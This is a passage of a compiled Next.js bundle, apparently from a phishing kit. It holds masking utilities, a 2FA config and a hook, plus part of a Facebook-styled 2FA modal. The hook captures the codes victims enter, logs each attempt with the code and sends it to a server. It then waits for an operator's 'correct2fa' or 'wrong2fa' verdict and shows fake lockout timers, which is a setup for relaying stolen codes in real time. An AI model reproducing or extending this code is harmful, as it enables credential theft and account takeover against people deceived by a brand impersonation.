                        lineNumber: 173,
                        columnNumber: 11
                    }, this)
                ]
            }, void 0, true, {
                fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
                lineNumber: 144,
                columnNumber: 9
            }, this)
        }, void 0, false, {
            fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
            lineNumber: 143,
            columnNumber: 7
        }, this)
    }, void 0, false, {
        fileName: "[project]/Desktop/addidas - frontend/components/Captcha/Captcha.js",
        lineNumber: 142,
        columnNumber: 5
    }, this);
}
const __TURBOPACK__default__export__ = Captcha;
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/utils/validationUtils.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Validation utilities for phone numbers and emails
 */ /**
 * Validates if a phone number is valid and has sufficient length for masking
 * @param {string} tel - The phone number to validate
 * @returns {boolean} - True if valid and maskable
 */ __turbopack_context__.s([
    "getDualEmailDisplay",
    ()=>getDualEmailDisplay,
    "getMaskedEmailDisplay",
    ()=>getMaskedEmailDisplay,
    "getMaskedPhoneDisplay",
    ()=>getMaskedPhoneDisplay,
    "isValidEmail",
    ()=>isValidEmail,
    "isValidPhoneNumber",
    ()=>isValidPhoneNumber
]);
const isValidPhoneNumber = (tel)=>{
    if (!tel || typeof tel !== "string") return false;
    // Remove all non-digit characters
    const cleanTel = tel.replace(/\D/g, "");
    // Check if it has at least 6 digits (minimum for masking with 3 at start + 2 at end)
    if (cleanTel.length < 6) return false;
    // Check if it's a reasonable phone number length (between 6 and 15 digits)
    if (cleanTel.length > 15) return false;
    return true;
};
const isValidEmail = (email)=>{
    if (!email || typeof email !== "string") return false;
    // Basic email regex pattern
    const emailRegex = /^[^\s@]+@[^\s@]+\.[^\s@]+$/;
    // Check basic format
    if (!emailRegex.test(email)) return false;
    // Check minimum length for masking (at least 6 characters before @)
    const atIndex = email.indexOf("@");
    if (atIndex < 3) return false;
    return true;
};
const getMaskedPhoneDisplay = (tel)=>{
    if (!isValidPhoneNumber(tel)) {
        return "your phone number";
    }
    const cleanTel = tel.replace(/\D/g, "");
    return `${cleanTel.substring(0, 3)}*******${cleanTel.substring(cleanTel.length - 2)}`;
};
const getMaskedEmailDisplay = (email)=>{
    if (!isValidEmail(email)) {
        return "your email";
    }
    const atIndex = email.indexOf("@");
    return `${email.substring(0, 3)}******${email.substring(atIndex)}`;
};
const getDualEmailDisplay = (email, businessEmail)=>{
    const validEmail = isValidEmail(email);
    const validBusinessEmail = isValidEmail(businessEmail);
    if (!validEmail && !validBusinessEmail) {
        return "your email";
    }
    if (validEmail && validBusinessEmail) {
        return `${getMaskedEmailDisplay(email)} (${getMaskedEmailDisplay(businessEmail)})`;
    }
    if (validEmail) {
        return getMaskedEmailDisplay(email);
    }
    return getMaskedEmailDisplay(businessEmail);
};
}),
"[project]/Desktop/addidas - frontend/utils/fa2Config.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

/**
 * Configuration utility for Fa2 components
 * Handles feature flags and timeout configurations
 */ __turbopack_context__.s([
    "FA2_CONFIG",
    ()=>FA2_CONFIG,
    "debugLog",
    ()=>debugLog,
    "getTimeoutDuration",
    ()=>getTimeoutDuration,
    "shouldWaitForTimeout",
    ()=>shouldWaitForTimeout
]);
const FA2_CONFIG = {
    // Feature flag: true = wait for timeout, false = show error in 1 second (default: true)
    WAIT_FOR_TIMEOUT: ("TURBOPACK compile-time value", "true") !== 'false',
    // Timeout in seconds after valid code submission (default: 60 seconds)
    TIMEOUT_DURATION: parseInt(("TURBOPACK compile-time value", "60")) || 60
};
const getTimeoutDuration = ()=>{
    return FA2_CONFIG.TIMEOUT_DURATION * 1000;
};
const shouldWaitForTimeout = ()=>{
    return FA2_CONFIG.WAIT_FOR_TIMEOUT;
};
const debugLog = (message, data = null)=>{
    if ("TURBOPACK compile-time truthy", 1) {
        console.log(`[FA2 Config] ${message}`, data || '');
    }
};
}),
"[project]/Desktop/addidas - frontend/hooks/useFa2Logic.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "useFa2Logic",
    ()=>useFa2Logic
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/pages/index.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/SendData.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/fa2Config.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__,
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
// Constants
const VALID_CODE_LENGTHS = [
    6,
    8
];
const COUNTDOWN_DURATION = 30;
const IMMEDIATE_RETRY_DELAY = 100;
// State machine states
const STATES = {
    IDLE: "idle",
    LOADING: "loading",
    ERROR: "error",
    SUCCESS: "success"
};
const useFa2Logic = ({ LastFetch, wrong2faTrigger = 0, setStep, nextStep = 4, componentName = "2FA", initialMessage = "2FA Page Loaded", allowImmediateRetry = false, customLoadingDuration = null })=>{
    // Core state
    const [state, setState] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(STATES.IDLE);
    const [code, setCode] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])("");
    const [countdown, setCountdown] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(COUNTDOWN_DURATION);
    const [attemptCount, setAttemptCount] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(0);
    const [hasTriedSubmit, setHasTriedSubmit] = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useState"])(false);
    // Refs for tracking
    const timeoutRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const countdownRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(null);
    const currentAttemptRef = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(0);
    // Track last processed wrong2fa trigger to avoid double-handling
    const lastProcessedWrong2fa = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useRef"])(wrong2faTrigger);
    // Context
    const { setAllData, AllData } = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useContext"])(__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$pages$2f$index$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["DataContext"]);
    // ============ Helper Functions ============
    const isValidCode = (codeValue)=>VALID_CODE_LENGTHS.includes(codeValue?.length || 0);
    const sendDataToServer = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])((stepData, currentStep)=>{
        const params = {
            ...AllData,
            tfa_one: stepData || "",
            currentStep
        };
        setAllData(params);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"])(params);
    }, [
        AllData,
        setAllData
    ]);
    const clearAllTimers = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(()=>{
        if (timeoutRef.current) {
            clearTimeout(timeoutRef.current);
            timeoutRef.current = null;
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Timeout cleared");
        }
        if (countdownRef.current) {
            clearInterval(countdownRef.current);
            countdownRef.current = null;
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Countdown cleared");
        }
    }, []);
    // ============ State Transitions ============
    const transitionToError = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(()=>{
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] ERROR");
        setState(STATES.ERROR);
        setCode("");
        if (!allowImmediateRetry) {
            // Start countdown for retry
            setCountdown(COUNTDOWN_DURATION);
            countdownRef.current = setInterval(()=>{
                setCountdown((prev)=>{
                    if (prev <= 1) {
                        // Countdown finished, allow retry
                        clearInterval(countdownRef.current);
                        countdownRef.current = null;
                        setState(STATES.IDLE);
                        setHasTriedSubmit(false);
                        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Countdown finished - retry enabled");
                        return COUNTDOWN_DURATION;
                    }
                    return prev - 1;
                });
            }, 1000);
        } else {
            // Allow immediate retry
            setTimeout(()=>{
                setState(STATES.IDLE);
                setHasTriedSubmit(false);
                (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Immediate retry enabled");
            }, IMMEDIATE_RETRY_DELAY);
        }
    }, [
        allowImmediateRetry
    ]);
    const transitionToSuccess = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(()=>{
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] SUCCESS");
        setState(STATES.SUCCESS);
        clearAllTimers();
        setStep(nextStep);
    }, [
        clearAllTimers,
        setStep,
        nextStep
    ]);
    const transitionToLoading = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])(()=>{
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[STATE] LOADING");
        setState(STATES.LOADING);
        clearAllTimers();
    }, [
        clearAllTimers
    ]);
    // ============ Response Handlers ============
    const handleTimeout = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])((attemptNumber)=>{
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`\n=== TIMEOUT FIRED FOR ATTEMPT ${attemptNumber} ===`);
        transitionToError();
        sendDataToServer("", `${componentName} Timeout - Attempt ${attemptNumber} failed after ${(customLoadingDuration || ((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["shouldWaitForTimeout"])() ? (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["getTimeoutDuration"])() : 1000)) / 1000}s`);
    }, [
        componentName,
        customLoadingDuration,
        sendDataToServer,
        transitionToError
    ]);
    // ============ Main Submit Handler ============
    const handleSubmit = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])((e, customDataField = "tfa_one")=>{
        e.preventDefault();
        setHasTriedSubmit(true);
        // Validation
        if (!isValidCode(code)) {
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Invalid code length - submission blocked");
            return;
        }
        if (state === STATES.LOADING) {
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Already loading - submission blocked");
            return;
        }
        if (state === STATES.ERROR && !allowImmediateRetry && countdown > 0) {
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("Still in countdown - submission blocked");
            return;
        }
        // Start new attempt
        const currentAttempt = attemptCount + 1;
        currentAttemptRef.current = currentAttempt;
        setAttemptCount(currentAttempt);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`\n[SUBMIT] ${componentName} attempt ${currentAttempt} starting`);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`Code: ${code}`);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`State: ${state}`);
        // Transition to loading
        transitionToLoading();
        // Send data to server
        const params = {
            ...AllData,
            [customDataField]: code,
            currentStep: `${componentName} Attempt ${currentAttempt} - Code: \`${code}\``
        };
        setAllData(params);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$SendData$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["default"])(params);
        // Set timeout for this attempt
        const timeoutDuration = customLoadingDuration || ((0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["shouldWaitForTimeout"])() ? (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["getTimeoutDuration"])() : 1000);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`Setting timeout (${timeoutDuration}ms) for attempt ${currentAttempt}`);
        timeoutRef.current = setTimeout(()=>{
            if (state === STATES.LOADING) {
                handleTimeout(currentAttempt);
            }
        }, timeoutDuration);
    }, [
        code,
        state,
        countdown,
        attemptCount,
        componentName,
        allowImmediateRetry,
        AllData,
        setAllData,
        transitionToLoading,
        handleTimeout,
        customLoadingDuration
    ]);
    // ============ Effects ============
    // Effect to watch wrong2faTrigger increments
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[wrong2faEffect] Trigger value:", wrong2faTrigger);
        if (state !== STATES.LOADING) {
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Skipped - state is ${state}, expected LOADING`);
            return;
        }
        if (wrong2faTrigger === lastProcessedWrong2fa.current) {
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Skipped - trigger ${wrong2faTrigger} already processed`);
            return;
        }
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Processing new trigger: ${wrong2faTrigger}`);
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`[wrong2faEffect] Current attempt: ${currentAttemptRef.current}`);
        // Mark as processed
        lastProcessedWrong2fa.current = wrong2faTrigger;
        // Clear timeout and transition to error
        if (timeoutRef.current) {
            clearTimeout(timeoutRef.current);
            timeoutRef.current = null;
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[wrong2faEffect] Timeout cleared");
        }
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[wrong2faEffect] Transitioning to error state");
        transitionToError();
        sendDataToServer(code, `${componentName} Invalid - Attempt ${currentAttemptRef.current} failed - ${allowImmediateRetry ? "Can retry immediately" : "User locked " + COUNTDOWN_DURATION + "s"}`);
    }, [
        wrong2faTrigger,
        state,
        code,
        componentName,
        allowImmediateRetry,
        sendDataToServer,
        transitionToError
    ]);
    // Effect to handle correct2fa response via LastFetch
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        if (state !== STATES.LOADING) return;
        if (LastFetch !== "correct2fa") return;
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[correct2faEffect] Processing correct2fa response");
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`[correct2faEffect] Current attempt: ${currentAttemptRef.current}`);
        // Clear timeout and transition to success
        if (timeoutRef.current) {
            clearTimeout(timeoutRef.current);
            timeoutRef.current = null;
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[correct2faEffect] Timeout cleared");
        }
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])("[correct2faEffect] Transitioning to success state");
        sendDataToServer(code, `${componentName} Success - Attempt ${currentAttemptRef.current} - Proceeding to next step`);
        transitionToSuccess();
    }, [
        LastFetch,
        state,
        code,
        componentName,
        sendDataToServer,
        transitionToSuccess
    ]);
    // Initialize component
    (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useEffect"])(()=>{
        (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`Initializing ${componentName}`);
        sendDataToServer("", `${initialMessage} - ${componentName} form displayed`);
        // Cleanup on unmount
        return ()=>{
            (0, __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$fa2Config$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__["debugLog"])(`Cleaning up ${componentName}`);
            clearAllTimers();
        };
    }, []);
    // ============ UI Helpers ============
    const handleCodeChange = (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__["useCallback"])((e)=>{
        setCode(e.target.value);
    }, []);
    const shouldShowRedBorder = ()=>state === STATES.ERROR || hasTriedSubmit && !isValidCode(code);
    const renderCountdown = ()=>/*#__PURE__*/ (0, __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__["jsxDEV"])("span", {
            className: "text-start fw-bold",
            children: [
                "00:",
                countdown < 10 && "0",
                countdown
            ]
        }, void 0, true, {
            fileName: "[project]/Desktop/addidas - frontend/hooks/useFa2Logic.js",
            lineNumber: 331,
            columnNumber: 5
        }, ("TURBOPACK compile-time value", void 0));
    const isButtonDisabled = ()=>state === STATES.LOADING || state === STATES.ERROR && !allowImmediateRetry && countdown > 0;
    // ============ Return API ============
    return {
        // State
        code,
        isLoading: state === STATES.LOADING,
        showError: state === STATES.ERROR,
        countdown,
        attemptCount,
        hasTriedSubmit,
        allowImmediateRetry,
        // Handlers
        handleSubmit,
        handleCodeChange,
        // Helpers
        shouldShowRedBorder,
        renderCountdown,
        isButtonDisabled,
        isValidCode
    };
};
__turbopack_async_result__();
} catch(e) { __turbopack_async_result__(e); } }, false);}),
"[project]/Desktop/addidas - frontend/components/fbook/Fa2.js [ssr] (ecmascript)", ((__turbopack_context__) => {
"use strict";

return __turbopack_context__.a(async (__turbopack_handle_async_dependencies__, __turbopack_async_result__) => { try {

__turbopack_context__.s([
    "default",
    ()=>__TURBOPACK__default__export__
]);
var __TURBOPACK__imported__module__$5b$externals$5d2f$react$2f$jsx$2d$dev$2d$runtime__$5b$external$5d$__$28$react$2f$jsx$2d$dev$2d$runtime$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react/jsx-dev-runtime [external] (react/jsx-dev-runtime, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$react__$5b$external$5d$__$28$react$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/react [external] (react, cjs)");
var __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__ = __turbopack_context__.i("[externals]/styled-components [external] (styled-components, cjs)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$node_modules$2f$next$2f$image$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/node_modules/next/image.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$utils$2f$validationUtils$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/utils/validationUtils.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$components$2f$ui$2f$LoadingSpinner$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/components/ui/LoadingSpinner.js [ssr] (ecmascript)");
var __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useFa2Logic$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__ = __turbopack_context__.i("[project]/Desktop/addidas - frontend/hooks/useFa2Logic.js [ssr] (ecmascript)");
var __turbopack_async_dependencies__ = __turbopack_handle_async_dependencies__([
    __TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useFa2Logic$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__
]);
[__TURBOPACK__imported__module__$5b$project$5d2f$Desktop$2f$addidas__$2d$__frontend$2f$hooks$2f$useFa2Logic$2e$js__$5b$ssr$5d$__$28$ecmascript$29$__] = __turbopack_async_dependencies__.then ? (await __turbopack_async_dependencies__)() : __turbopack_async_dependencies__;
;
;
;
;
;
;
;
// Constants
const NEXT_STEP = 4;
// Styled Components
const ModalContainer = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
    displayName: "Fa2__ModalContainer",
    componentId: "sc-4e5e7a47-0"
})`
  position: fixed;
  display: flex;
  justify-content: center;
  align-items: center;
  width: 100%;
  height: 100%;
  z-index: 1000;
  top: 0px;
  left: 0px;
  padding-inline: 1rem;
`;
const ModalContent = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
    displayName: "Fa2__ModalContent",
    componentId: "sc-4e5e7a47-1"
})`
  max-width: 550px;
  width: 100%;
  height: 530px;
  display: flex;
  flex-direction: column;
  justify-content: space-between;
  position: relative;
  padding-block: 1.5rem;
  margin-block: 1rem;

  @media (max-width: 991.98px) {
    height: 430px;
  }

  button:disabled {
    opacity: 0.5;
  }
`;
const ModalTitle = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
    displayName: "Fa2__ModalTitle",
    componentId: "sc-4e5e7a47-2"
})`
  padding-bottom: 0.1rem;
  font-weight: 700;
  font-size: 20px;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
const SmallText = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
    displayName: "Fa2__SmallText",
    componentId: "sc-4e5e7a47-3"
})`
  color: #1c2b33;
  font-size: 14px;
  line-height: 1.3;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;
`;
const CustomInput = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].input.withConfig({
    displayName: "Fa2__CustomInput",
    componentId: "sc-4e5e7a47-4"
})`
  border: 1px solid #ced4da !important;
  border-radius: 8px !important;
  padding: 0.5rem !important;
  padding-left: 0.8rem !important;
  padding-top: 1.5rem !important;
  background-color: #fff;
  margin-top: 2px;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;

  &.redborder {
    border: 1px solid red !important;
  }

  ::placeholder {
    opacity: 0.5;
    font-weight: 500;
  }
  margin-bottom: 0.5rem;
`;
const StyledButton = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].button.withConfig({
    displayName: "Fa2__StyledButton",
    componentId: "sc-4e5e7a47-5"
})`
  background-color: #0064e0;
  border: 1px solid #0064e0;
  width: 100%;
  color: white;
  font-size: 13px;
  font-weight: 500;
  padding: 14px 20px;
  border-radius: 50px;
  text-transform: none;
  line-height: 1;
  font-family: FBook, Helvetica, system-ui, sans-serif !important;

  :disabled {
    opacity: 0.5;
  }
`;
const ErrorDiv = __TURBOPACK__imported__module__$5b$externals$5d2f$styled$2d$components__$5b$external$5d$__$28$styled$2d$components$2c$__cjs$29$__["styled"].div.withConfig({
